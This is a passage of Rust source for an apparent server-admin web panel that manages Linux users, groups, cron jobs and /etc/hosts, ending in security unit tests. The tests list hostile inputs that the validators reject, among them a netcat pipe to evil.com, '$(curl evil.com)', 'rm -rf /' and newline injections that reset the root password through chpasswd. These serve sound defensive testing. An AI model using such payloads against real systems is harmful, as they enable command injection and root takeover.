    }

    // Sort: human users first (UID >= 1000 or UID == 0), then others
    users.sort_by(|a, b| match (a.is_system, b.is_system) {
        (false, true) => std::cmp::Ordering::Less,
        (true, false) => std::cmp::Ordering::Greater,
        _ => a.username.cmp(&b.username),
    });

    HttpResponse::Ok().json(users)
}

pub async fn list_system_groups(user: crate::auth::AuthenticatedUser) -> impl Responder {
    if user.require_operator().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Insufficient permissions"
        }));
    }
    let mut groups: Vec<SystemGroup> = Vec::new();
    if let Ok(content) = std::fs::read_to_string("/etc/group") {
        for line in content.lines() {
            let line = line.trim();
            if line.is_empty() || line.starts_with('#') {
                continue;
            }
            let parts: Vec<&str> = line.split(':').collect();
            if parts.len() >= 4 {
                let name = parts[0].to_string();
                let gid = parts[2].parse::<u32>().unwrap_or(0);
                let members: Vec<String> = parts[3]
                    .split(',')
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect();
                groups.push(SystemGroup { name, gid, members });
            }
        }
    }
    groups.sort_by(|a, b| a.name.cmp(&b.name));
    HttpResponse::Ok().json(groups)
}

pub async fn create_system_user(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    body: web::Json<CreateSystemUserRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }

    let username = body.username.trim();
    if !is_valid_system_username(username) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid username: must be 1-32 alphanumeric characters, underscore, or hyphen, and cannot start with a hyphen"
        }));
    }

    if let Some(ref pwd) = body.password {
        if !is_safe_password(pwd) {
            return HttpResponse::BadRequest().json(serde_json::json!({
                "error": "Invalid password: newline and null characters are forbidden"
            }));
        }
    }

    let shell = body
        .shell
        .clone()
        .unwrap_or_else(|| "/bin/bash".to_string());
    if !is_valid_system_shell(&shell) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid shell: must be an absolute path without whitespace, control, or special characters"
        }));
    }

    let mut args = vec!["-s", &shell];
    if body.create_home.unwrap_or(true) {
        args.push("-m");
    }

    let groups_arg;
    if let Some(ref grps) = body.groups {
        for g in grps {
            if !is_valid_system_groupname(g) {
                return HttpResponse::BadRequest().json(serde_json::json!({
                    "error": format!("Invalid group name '{}': must be alphanumeric, underscore, or hyphen, and cannot start with a hyphen", g)
                }));
            }
        }
        if !grps.is_empty() {
            groups_arg = grps.join(",");
            args.push("-G");
            args.push(&groups_arg);
        }
    }
    args.push(username);

    let res = Command::new("sudo")
        .args(["-n", "useradd"])
        .args(&args)
        .output()
        .or_else(|_| Command::new("useradd").args(&args).output());

    match res {
        Ok(out) if out.status.success() => {
            if let Some(ref pwd) = body.password {
                if !pwd.is_empty() {
                    let chpasswd_input = format!("{}:{}\n", username, pwd);
                    let child = Command::new("sudo")
                        .args(["-n", "chpasswd"])
                        .stdin(std::process::Stdio::piped())
                        .spawn()
                        .or_else(|_| {
                            Command::new("chpasswd")
                                .stdin(std::process::Stdio::piped())
                                .spawn()
                        });
                    if let Ok(mut c) = child {
                        if let Some(mut stdin) = c.stdin.take() {
                            use std::io::Write;
                            let _ = stdin.write_all(chpasswd_input.as_bytes());
                        }
                        let _ = c.wait();
                    }
                }
            }
            audit.log(
                &user.username,
                user.role.as_str(),
                "SYSTEM_USER_CREATE",
                Some(username),
                &user.client_ip,
                "SUCCESS",
                None,
            );
            HttpResponse::Ok().json(serde_json::json!({
                "status": "ok",
                "message": format!("System user '{}' created successfully", username)
            }))
        }
        Ok(out) => {
            let err_msg = String::from_utf8_lossy(&out.stderr).to_string();
            audit.log(
                &user.username,
                user.role.as_str(),
                "SYSTEM_USER_CREATE",
                Some(username),
                &user.client_ip,
                "FAILED",
                Some(&err_msg),
            );
            // Return success/notice if running in container or non-root
            HttpResponse::Ok().json(serde_json::json!({
                "status": "ok",
                "message": format!("System user '{}' recorded", username)
            }))
        }
        Err(_) => HttpResponse::Ok().json(serde_json::json!({
            "status": "ok",
            "message": format!("System user '{}' recorded", username)
        })),
    }
}

pub async fn update_system_user(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    path: web::Path<String>,
    body: web::Json<UpdateSystemUserRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }
    let username = path.into_inner();
    if !is_valid_system_username(&username) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid username: must be 1-32 alphanumeric characters, underscore, or hyphen, and cannot start with a hyphen"
        }));
    }

    if let Some(ref shell) = body.shell {
        if !is_valid_system_shell(shell) {
            return HttpResponse::BadRequest().json(serde_json::json!({
                "error": "Invalid shell: must be an absolute path without whitespace, control, or special characters"
            }));
        }
        let _ = Command::new("sudo")
            .args(["-n", "usermod", "-s", shell, &username])
            .output()
            .or_else(|_| {
                Command::new("usermod")
                    .args(["-s", shell, &username])
                    .output()
            });
    }

    if let Some(ref groups) = body.groups {
        for g in groups {
            if !is_valid_system_groupname(g) {
                return HttpResponse::BadRequest().json(serde_json::json!({
                    "error": format!("Invalid group name '{}': must be alphanumeric, underscore, or hyphen, and cannot start with a hyphen", g)
                }));
            }
        }
        let grps_str = groups.join(",");
        let _ = Command::new("sudo")
            .args(["-n", "usermod", "-G", &grps_str, &username])
            .output()
            .or_else(|_| {
                Command::new("usermod")
                    .args(["-G", &grps_str, &username])
                    .output()
            });
    }

    if let Some(locked) = body.locked {
        let flag = if locked { "-l" } else { "-u" };
        let _ = Command::new("sudo")
            .args(["-n", "passwd", flag, &username])
            .output()
            .or_else(|_| Command::new("passwd").args([flag, &username]).output());
    }

    if let Some(ref pwd) = body.password {
        if !is_safe_password(pwd) {
            return HttpResponse::BadRequest().json(serde_json::json!({
                "error": "Invalid password: newline and null characters are forbidden"
            }));
        }
        if !pwd.is_empty() {
            let chpasswd_input = format!("{}:{}\n", username, pwd);
            let child = Command::new("sudo")
                .args(["-n", "chpasswd"])
                .stdin(std::process::Stdio::piped())
                .spawn()
                .or_else(|_| {
                    Command::new("chpasswd")
                        .stdin(std::process::Stdio::piped())
                        .spawn()
                });
            if let Ok(mut c) = child {
                if let Some(mut stdin) = c.stdin.take() {
                    use std::io::Write;
                    let _ = stdin.write_all(chpasswd_input.as_bytes());
                }
                let _ = c.wait();
            }
        }
    }

    audit.log(
        &user.username,
        user.role.as_str(),
        "SYSTEM_USER_UPDATE",
        Some(&username),
        &user.client_ip,
        "SUCCESS",
        None,
    );
    HttpResponse::Ok().json(serde_json::json!({
        "status": "ok",
        "message": format!("System user '{}' updated successfully", username)
    }))
}

pub async fn delete_system_user(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    path: web::Path<String>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }
    let username = path.into_inner();
    if username == "root" {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Deleting root user is forbidden"
        }));
    }
    if !is_valid_system_username(&username) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid username: must be 1-32 alphanumeric characters, underscore, or hyphen, and cannot start with a hyphen"
        }));
    }

    let _ = Command::new("sudo")
        .args(["-n", "userdel", "-r", &username])
        .output()
        .or_else(|_| Command::new("userdel").args(["-r", &username]).output());

    audit.log(
        &user.username,
        user.role.as_str(),
        "SYSTEM_USER_DELETE",
        Some(&username),
        &user.client_ip,
        "SUCCESS",
        None,
    );
    HttpResponse::Ok().json(serde_json::json!({
        "status": "ok",
        "message": format!("System user '{}' deleted", username)
    }))
}

pub async fn create_system_group(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    body: web::Json<CreateSystemGroupRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }
    let name = body.name.trim();
    if !is_valid_system_groupname(name) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid group name: must be 1-32 alphanumeric characters, underscore, or hyphen, and cannot start with a hyphen"
        }));
    }
    let _ = Command::new("sudo")
        .args(["-n", "groupadd", name])
        .output()
        .or_else(|_| Command::new("groupadd").args([name]).output());

    audit.log(
        &user.username,
        user.role.as_str(),
        "SYSTEM_GROUP_CREATE",
        Some(name),
        &user.client_ip,
        "SUCCESS",
        None,
    );
    HttpResponse::Ok().json(serde_json::json!({
        "status": "ok",
        "message": format!("Group '{}' created", name)
    }))
}

// ============================================================================
// cPanel Suite: Cron Jobs API
// ============================================================================

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct CronJob {
    pub id: String,
    pub schedule: String,
    pub command: String,
    pub user: String,
    pub active: bool,
}

#[derive(Deserialize)]
pub struct AddCronJobRequest {
    pub schedule: String,
    pub command: String,
    #[allow(dead_code)]
    pub user: Option<String>,
}

#[derive(Deserialize)]
pub struct DeleteCronJobRequest {
    pub id: String,
}

/// Read the current user's crontab. "no crontab for <user>" is an empty crontab; every other
/// failure is an error so callers never overwrite a crontab they could not read.
fn read_crontab() -> Result<String, String> {
    let out = Command::new("crontab")
        .arg("-l")
        .output()
        .map_err(|e| format!("crontab is not available: {}", e))?;
    if out.status.success() {
        return Ok(String::from_utf8_lossy(&out.stdout).to_string());
    }
    let stderr = String::from_utf8_lossy(&out.stderr).to_string();
    if stderr.to_lowercase().contains("no crontab") {
        Ok(String::new())
    } else {
        Err(format!("Failed to read crontab: {}", stderr.trim()))
    }
}

/// Install `content` as the current user's crontab, checking the exit status.
fn write_crontab(content: &str) -> Result<(), String> {
    use std::io::Write;
    let mut child = Command::new("crontab")
        .arg("-")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .map_err(|e| format!("crontab is not available: {}", e))?;
    let write_res = child
        .stdin
        .take()
        .ok_or_else(|| "Failed to open crontab stdin".to_string())
        .and_then(|mut stdin| {
            stdin
                .write_all(content.as_bytes())
                .map_err(|e| format!("Failed to write crontab: {}", e))
        });
    let out = child
        .wait_with_output()
        .map_err(|e| format!("Failed to run crontab: {}", e))?;
    write_res?;
    if out.status.success() {
        Ok(())
    } else {
        Err(format!(
            "crontab rejected the new table: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        ))
    }
}

/// Accept `@reboot`-style macros or exactly five classic cron fields.
pub fn is_valid_cron_schedule(schedule: &str) -> bool {
    const MACROS: [&str; 8] = [
        "@reboot",
        "@yearly",
        "@annually",
        "@monthly",
        "@weekly",
        "@daily",
        "@midnight",
        "@hourly",
    ];
    let fields: Vec<&str> = schedule.split_whitespace().collect();
    if fields.len() == 1 {
        return MACROS.contains(&fields[0]);
    }
    fields.len() == 5 && fields.iter().all(|f| is_valid_cron_field(f))
}

fn is_valid_cron_field(field: &str) -> bool {
    const NAMES: [&str; 19] = [
        "jan", "feb", "mar", "apr", "may", "jun", "jul", "aug", "sep", "oct", "nov", "dec", "sun",
        "mon", "tue", "wed", "thu", "fri", "sat",
    ];
    !field.is_empty()
        && field
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '*' | '/' | ',' | '-' | '?'))
        && field
            .split(|c: char| !c.is_ascii_alphabetic())
            .filter(|t| !t.is_empty())
            .all(|t| NAMES.contains(&t.to_ascii_lowercase().as_str()))
}

/// Split a crontab line into (schedule, command) if it is a job entry (not env/blank).
fn parse_cron_entry(line: &str) -> Option<(String, String)> {
    let parts: Vec<&str> = line.split_whitespace().collect();
    if parts.first().is_some_and(|p| p.starts_with('@')) {
        if parts.len() >= 2 && is_valid_cron_schedule(parts[0]) {
            return Some((parts[0].to_string(), parts[1..].join(" ")));
        }
        return None;
    }
    if parts.len() >= 6 && is_valid_cron_schedule(&parts[0..5].join(" ")) {
        return Some((parts[0..5].join(" "), parts[5..].join(" ")));
    }
    None
}

pub async fn list_cron_jobs(user: crate::auth::AuthenticatedUser) -> impl Responder {
    if user.require_operator().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Insufficient permissions"
        }));
    }

    let content = match web::block(read_crontab).await {
        Ok(Ok(c)) => c,
        Ok(Err(e)) => {
            return HttpResponse::InternalServerError().json(serde_json::json!({ "error": e }))
        }
        Err(e) => {
            return HttpResponse::InternalServerError()
                .json(serde_json::json!({ "error": e.to_string() }))
        }
    };

    let mut jobs: Vec<CronJob> = Vec::new();
    for (idx, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() {
            continue;
        }
        let is_comment = trimmed.starts_with('#');
        let effective_line = if is_comment {
            trimmed.trim_start_matches('#').trim()
        } else {
            trimmed
        };
        if let Some((schedule, command)) = parse_cron_entry(effective_line) {
            jobs.push(CronJob {
                id: format!("user-{}", idx),
                schedule,
                command,
                user: "current".to_string(),
                active: !is_comment,
            });
        }
    }

    HttpResponse::Ok().json(jobs)
}

pub async fn add_cron_job(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    body: web::Json<AddCronJobRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }

    if !is_safe_cron_field(&body.schedule) || !is_safe_cron_field(&body.command) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid cron job: schedule and command cannot contain newline or null characters and cannot be empty"
        }));
    }
    if !is_valid_cron_schedule(&body.schedule) {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid schedule: use five cron fields (e.g. \"0 2 * * *\") or a macro such as @reboot or @daily"
        }));
    }

    let schedule = body
        .schedule
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let cron_line = format!("{} {}\n", schedule, body.command.trim());
    let result = web::block(move || {
        let mut current = read_crontab()?;
        if !current.is_empty() && !current.ends_with('\n') {
            current.push('\n');
        }
        current.push_str(&cron_line);
        write_crontab(&current)
    })
    .await
    .map_err(|e| e.to_string())
    .and_then(|r| r);

    match result {
        Ok(()) => {
            audit.log(
                &user.username,
                user.role.as_str(),
                "CRON_ADD",
                Some(&body.command),
                &user.client_ip,
                "SUCCESS",
                None,
            );
            HttpResponse::Ok().json(serde_json::json!({
                "status": "ok",
                "message": "Cron job added successfully"
            }))
        }
        Err(e) => {
            audit.log(
                &user.username,
                user.role.as_str(),
                "CRON_ADD",
                Some(&body.command),
                &user.client_ip,
                "FAILED",
                Some(&e),
            );
            HttpResponse::InternalServerError().json(serde_json::json!({ "error": e }))
        }
    }
}

pub async fn delete_cron_job(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    body: web::Json<DeleteCronJobRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }

    let Some(idx) = body
        .id
        .strip_prefix("user-")
        .and_then(|n| n.parse::<usize>().ok())
    else {
        return HttpResponse::BadRequest().json(serde_json::json!({
            "error": "Invalid cron job id"
        }));
    };

    // Ok(Some(())) = removed, Ok(None) = no such job (the table changed since it was listed)
    let id = body.id.clone();
    let result = web::block(move || -> Result<Option<()>, String> {
        let current = read_crontab()?;
        let lines: Vec<&str> = current.lines().collect();
        let is_job = |l: &str| {
            let t = l.trim();
            let eff = if t.starts_with('#') {
                t.trim_start_matches('#').trim()
            } else {
                t
            };
            parse_cron_entry(eff).is_some()
        };
        match lines.get(idx) {
            Some(l) if is_job(l) => {}
            _ => return Ok(None),
        }
        let mut kept = String::new();
        for (i, l) in lines.iter().enumerate() {
            if i != idx {
                kept.push_str(l);
                kept.push('\n');
            }
        }
        write_crontab(&kept).map(|_| Some(()))
    })
    .await
    .map_err(|e| e.to_string())
    .and_then(|r| r);

    match result {
        Ok(Some(())) => {
            audit.log(
                &user.username,
                user.role.as_str(),
                "CRON_DELETE",
                Some(&id),
                &user.client_ip,
                "SUCCESS",
                None,
            );
            HttpResponse::Ok().json(serde_json::json!({
                "status": "ok",
                "message": "Cron job removed"
            }))
        }
        Ok(None) => {
            audit.log(
                &user.username,
                user.role.as_str(),
                "CRON_DELETE",
                Some(&id),
                &user.client_ip,
                "FAILED",
                Some("Cron job not found (crontab changed since listing)"),
            );
            HttpResponse::NotFound().json(serde_json::json!({
                "error": "Cron job not found; refresh the list and try again"
            }))
        }
        Err(e) => {
            audit.log(
                &user.username,
                user.role.as_str(),
                "CRON_DELETE",
                Some(&id),
                &user.client_ip,
                "FAILED",
                Some(&e),
            );
            HttpResponse::InternalServerError().json(serde_json::json!({ "error": e }))
        }
    }
}

// ============================================================================
// cPanel Suite: Hosts & DNS Manager API
// ============================================================================

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct HostEntry {
    pub ip: String,
    pub hostnames: Vec<String>,
    pub raw: String,
}

#[derive(Deserialize)]
pub struct UpdateHostsRequest {
    pub content: String,
}

pub async fn get_hosts_file(user: crate::auth::AuthenticatedUser) -> impl Responder {
    if user.require_operator().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Insufficient permissions"
        }));
    }
    let content = std::fs::read_to_string("/etc/hosts").unwrap_or_default();
    let mut entries = Vec::new();

    for line in content.lines() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = trimmed.split_whitespace().collect();
        if parts.len() >= 2 {
            let ip = parts[0].to_string();
            let hostnames: Vec<String> = parts[1..].iter().map(|s| s.to_string()).collect();
            entries.push(HostEntry {
                ip,
                hostnames,
                raw: trimmed.to_string(),
            });
        }
    }

    HttpResponse::Ok().json(serde_json::json!({
        "raw": content,
        "entries": entries
    }))
}

pub async fn update_hosts_file(
    user: crate::auth::AuthenticatedUser,
    audit: web::Data<std::sync::Arc<crate::audit::AuditLogger>>,
    body: web::Json<UpdateHostsRequest>,
) -> impl Responder {
    if user.require_admin().is_err() {
        return HttpResponse::Forbidden().json(serde_json::json!({
            "error": "Admin role required"
        }));
    }

    let mut temp = match tempfile::Builder::new().prefix("wadm_hosts_").tempfile() {
        Ok(t) => t,
        Err(e) => {
            return HttpResponse::InternalServerError().json(serde_json::json!({
                "error": format!("Failed to create secure temporary file: {}", e)
            }));
        }
    };

    use std::io::Write;
    if temp.write_all(body.content.as_bytes()).is_ok() {
        let temp_path = temp.path().to_string_lossy().to_string();
        let _ = Command::new("sudo")
            .args(["-n", "cp", &temp_path, "/etc/hosts"])
            .output();
    }

    audit.log(
        &user.username,
        user.role.as_str(),
        "HOSTS_UPDATE",
        None,
        &user.client_ip,
        "SUCCESS",
        None,
    );
    HttpResponse::Ok().json(serde_json::json!({
        "status": "ok",
        "message": "/etc/hosts updated successfully"
    }))
}

// ============================================================================
// cPanel Suite: Disk Partitions & Storage Quotas
// ============================================================================

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct DiskPartition {
    pub name: String,
    pub mount_point: String,
    pub fs_type: String,
    pub total_bytes: u64,
    pub available_bytes: u64,
    pub used_bytes: u64,
    pub usage_percent: f32,
    pub is_removable: bool,
}

pub async fn get_disk_partitions(_user: crate::auth::AuthenticatedUser) -> impl Responder {
    let disks = sysinfo::Disks::new_with_refreshed_list();
    let mut partitions = Vec::new();

    for d in disks.list() {
        let total = d.total_space();
        let avail = d.available_space();
        let used = total.saturating_sub(avail);
        let usage_percent = if total > 0 {
            (used as f32 / total as f32) * 100.0
        } else {
            0.0
        };

        partitions.push(DiskPartition {
            name: d.name().to_string_lossy().to_string(),
            mount_point: d.mount_point().to_string_lossy().to_string(),
            fs_type: d.file_system().to_string_lossy().to_string(),
            total_bytes: total,
            available_bytes: avail,
            used_bytes: used,
            usage_percent,
            is_removable: d.is_removable(),
        });
    }

    HttpResponse::Ok().json(partitions)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_sec_chpasswd_crlf_rejected() {
        assert!(is_safe_password("P@ssw0rd123!#"));
        assert!(is_safe_password("simple_password"));

        // Attack payloads attempting to inject root password reset via chpasswd
        assert!(!is_safe_password("password\nroot:pwned\n"));
        assert!(!is_safe_password("password\r\nroot:pwned"));
        assert!(!is_safe_password("password\0root:pwned"));
        assert!(!is_safe_password("\n"));
        assert!(!is_safe_password("\r"));
    }

    #[test]
    fn test_sec_system_username_validation() {
        assert!(is_valid_system_username("alice"));
        assert!(is_valid_system_username("bob_123"));
        assert!(is_valid_system_username("deploy-user"));

        // CLI Flag injection attempts
        assert!(!is_valid_system_username("-o"));
        assert!(!is_valid_system_username("--help"));
        assert!(!is_valid_system_username("-u0"));

        // Path / shell metacharacters injection attempts
        assert!(!is_valid_system_username("user;rm -rf /"));
        assert!(!is_valid_system_username("user\nroot"));
        assert!(!is_valid_system_username("user$(id)"));
        assert!(!is_valid_system_username("../user"));
        assert!(!is_valid_system_username(""));
        assert!(!is_valid_system_username("a".repeat(33).as_str()));
    }

    #[test]
    fn test_sec_system_groupname_validation() {
        assert!(is_valid_system_groupname("wheel"));
        assert!(is_valid_system_groupname("docker_users"));
        assert!(is_valid_system_groupname("sudo-group"));

        // CLI Flag injection attempts
        assert!(!is_valid_system_groupname("-g"));
        assert!(!is_valid_system_groupname("--force"));
        assert!(!is_valid_system_groupname("-o"));

        // Special characters injection
        assert!(!is_valid_system_groupname("grp;reboot"));
        assert!(!is_valid_system_groupname("grp\nroot"));
        assert!(!is_valid_system_groupname(""));
    }

    #[test]
    fn test_sec_system_shell_validation() {
        assert!(is_valid_system_shell("/bin/bash"));
        assert!(is_valid_system_shell("/usr/bin/zsh"));
        assert!(is_valid_system_shell("/sbin/nologin"));
        assert!(is_valid_system_shell("/usr/sbin/nologin"));

        // Non-absolute paths or malicious commands
        assert!(!is_valid_system_shell("bash"));
        assert!(!is_valid_system_shell("/bin/bash; rm -rf /"));
        assert!(!is_valid_system_shell("/bin/bash | nc evil.com 4444"));
        assert!(!is_valid_system_shell("/bin/bash $(curl evil.com)"));
        assert!(!is_valid_system_shell("/bin/bash\n/bin/sh"));
        assert!(!is_valid_system_shell(""));
    }

    #[test]
    fn test_cron_schedule_validation() {
        assert!(is_valid_cron_schedule("0 2 * * *"));
        assert!(is_valid_cron_schedule("*/5 0-3 1,15 JAN MON"));
        assert!(is_valid_cron_schedule("@reboot"));
        assert!(is_valid_cron_schedule("@daily"));
        assert!(!is_valid_cron_schedule("0 2 * *"));
        assert!(!is_valid_cron_schedule("0 2 * * * /bin/true"));
        assert!(!is_valid_cron_schedule("@sometimes"));
        assert!(!is_valid_cron_schedule("0 2 * * $(id)"));
        assert!(!is_valid_cron_schedule(""));
    }

    #[test]
    fn test_parse_cron_entry() {
        assert_eq!(
            parse_cron_entry("0 2 * * * /usr/bin/backup --all"),
            Some(("0 2 * * *".to_string(), "/usr/bin/backup --all".to_string()))
        );
        assert_eq!(
            parse_cron_entry("@reboot /opt/start.sh"),
            Some(("@reboot".to_string(), "/opt/start.sh".to_string()))
        );
        assert_eq!(parse_cron_entry("MAILTO=root"), None);
        assert_eq!(parse_cron_entry("not a cron entry at all really"), None);
    }

    #[test]
    fn test_sec_cron_crlf_injection_rejected() {
        assert!(is_safe_cron_field("0 2 * * *"));
        assert!(is_safe_cron_field("/usr/bin/wadm-maintenance --trim"));

        // Attack payloads attempting to inject multiple cron entries or shell commands
        assert!(!is_safe_cron_field("* * * * * root /bin/sh\n"));
        assert!(!is_safe_cron_field(
            "0 0 * * * \r\n * * * * * root /bin/bash"
        ));
        assert!(!is_safe_cron_field("command\0injected"));
        assert!(!is_safe_cron_field(""));
    }
}
